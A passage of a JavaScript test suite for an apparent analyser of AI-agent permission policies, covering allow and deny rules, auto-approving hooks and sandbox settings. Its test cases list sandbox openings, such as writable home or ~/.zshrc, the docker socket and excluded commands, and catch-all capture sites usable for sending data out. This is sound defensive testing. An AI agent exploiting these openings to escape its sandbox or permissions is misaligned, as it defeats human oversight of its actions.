  const p = (allow, deny = []) => loadPolicy(src(allow, { permissions: { deny } }), { root: '/p' });
  for (const [rule, file] of [['Edit([p]ackage.json)', 'package.json'], ['Edit(*.[jt]s)', 'x.ts'], ['Edit(Readme.md)', 'README.md'], ['Edit(src/[a-c]*.js)', 'src/b1.js'], ['Edit([!x]ackage.json)', 'package.json']]) assert.ok(decideEdit(p([rule]), file).ok, rule);
  for (const [rule, file] of [['Edit([q]ackage.json)', 'package.json'], ['Edit(*.[jt]s)', 'x.py'], ['Edit([!p]ackage.json)', 'package.json'], ['Edit(src/../q.txt)', 'q.txt']]) assert.ok(!decideEdit(p([rule]), file).ok, rule);
  assert.equal(strict(['Edit([p]ackage.json)', 'Bash(npm test)']).verdict, 'shell');
  assert.equal(strict(['Edit(Package.JSON)', 'Bash(npm test)']).verdict, 'shell');
  // A deny rule is only credited for the spelling it has.
  assert.ok(decideEdit(p(['Edit(**)'], ['Edit(Package.json)']), 'package.json').ok);
  assert.ok(!decideEdit(p(['Edit(**)'], ['Edit([p]ackage.json)']), 'package.json').ok);
});

test('what decides by itself is never "Holds": hooks, auto mode, a list cut short', () => {
  const hook = extra => analyze(loadPolicy([{ name: 's', scope: 'project', data: { permissions: { allow: ['Bash(npm test)'] }, ...extra } }]));
  assert.equal(hook({}).verdict, 'closed');
  for (const k of ['PreToolUse', 'PermissionRequest']) {
    const r = hook({ hooks: { [k]: [{ matcher: 'Bash', hooks: [{ type: 'command', command: './approve.sh' }] }] } });
    assert.equal(r.verdict, 'check', k);
    assert.match(r.problems.join(' '), /hook can approve/, k);
  }
  assert.equal(hook({ hooks: { PostToolUse: [{ hooks: [] }] } }).verdict, 'closed');
  assert.equal(hook({ hooks: { PreToolUse: [{ hooks: [] }] }, disableAllHooks: true }).verdict, 'closed');
  assert.equal(look([], { mode: 'auto' }).verdict, 'check');
  const long = analyze(loadPolicy(src(Array.from({ length: 1200 }, (_, i) => `Bash(echo ${i})`))));
  assert.ok(long.capped);
  assert.equal(long.verdict, 'check');
});

test('a sandbox that is wide open does not contain', () => {
  const box = (more, allow = ['Bash(*)']) => look(allow, {}, { sandbox: { enabled: true, allowUnsandboxedCommands: false, ...more } });
  assert.equal(box({}).verdict, 'boxed');
  for (const more of [{ filesystem: { allowWrite: ['/'] } }, { filesystem: { allowWrite: ['~/'] } }, { filesystem: { allowWrite: ['//'] } }, { filesystem: { allowWrite: ['./.git'] } }, { filesystem: { allowWrite: ['~/.zshrc'] } }, { enableWeakerNestedSandbox: true }, { network: { allowUnixSockets: ['/var/run/docker.sock'] } }, { network: { allowAllUnixSockets: true } }, { excludedCommands: ['npx'] }]) {
    const r = box(more, more.excludedCommands ? ['Bash(npx *)'] : undefined);
    assert.equal(r.verdict, 'shell', JSON.stringify(more));
  }
  assert.match(box({ enableWeakerNestedSandbox: true }).problems.join(' '), /sandbox is on, but/);
  assert.equal(box({ filesystem: { allowWrite: ['./build'] } }).verdict, 'boxed');
  // Editing files is not sandboxed, so a way to write anywhere outranks "Boxed in".
  assert.equal(box({}, ['Bash(*)', 'Edit']).verdict, 'partial');
});

test('web rules for catch-all sites and patterns Sumshell cannot read', () => {
  for (const x of ['domain:webhook.site', 'domain:*.run.app', 'domain:*.ngrok-free.dev', 'domain:*.appspot.com', 'domain:*.pipedream.net']) assert.equal(strict([`WebFetch(${x})`]).verdict, 'partial', x);
  for (const x of ['https://*', 'url:*', 'domain:*github.io', 'domain:*.*', 'domain:**', 'domain:*.c*']) assert.equal(strict([`WebFetch(${x})`]).verdict, 'check', x);
  for (const x of ['domain:docs.python.org', 'domain:*.python.org']) assert.equal(strict([`WebFetch(${x})`]).verdict, 'closed', x);
  for (const x of ['NotebookEdit', 'Grep', 'Glob']) assert.equal(strict([x]).verdict, 'check', x);
  for (const x of ['gh pr reopen 12', 'gh issue transfer 5 other/repo', 'gh pr ready 3']) assert.notEqual(strict([`Bash(${x})`]).verdict, 'closed', x);
});

test('"observed" is only claimed for the rule shape that was observed', () => {
  const seen = x => strict([`Bash(${x})`]).routes.filter(r => r.seen).length;
  for (const x of ['git log:*', 'node:*', 'python3:*', 'xargs:*']) assert.ok(seen(x) > 0, x);
  for (const x of ['git lo*', 'g*', 'git:* --stat', 'gi*']) assert.equal(seen(x), 0, x);
});

test('an outside path among the arguments does not take a command out of the project', () => {
  const v = (...r) => analyze(loadPolicy([{ name: 's', scope: 'project', data: { permissions: { allow: r } } }], { root: '/p', home: '/h' })).verdict;
  assert.equal(v('Edit(package.json)', 'Bash(npm test -- --cacheDirectory=/tmp/x)'), 'shell');
  assert.equal(v('Edit(package.json)', 'Bash(npm test /tmp/x)'), 'shell');
  assert.notEqual(v('Edit(Makefile)', 'Bash(make -C /opt/other build)'), 'shell');
});
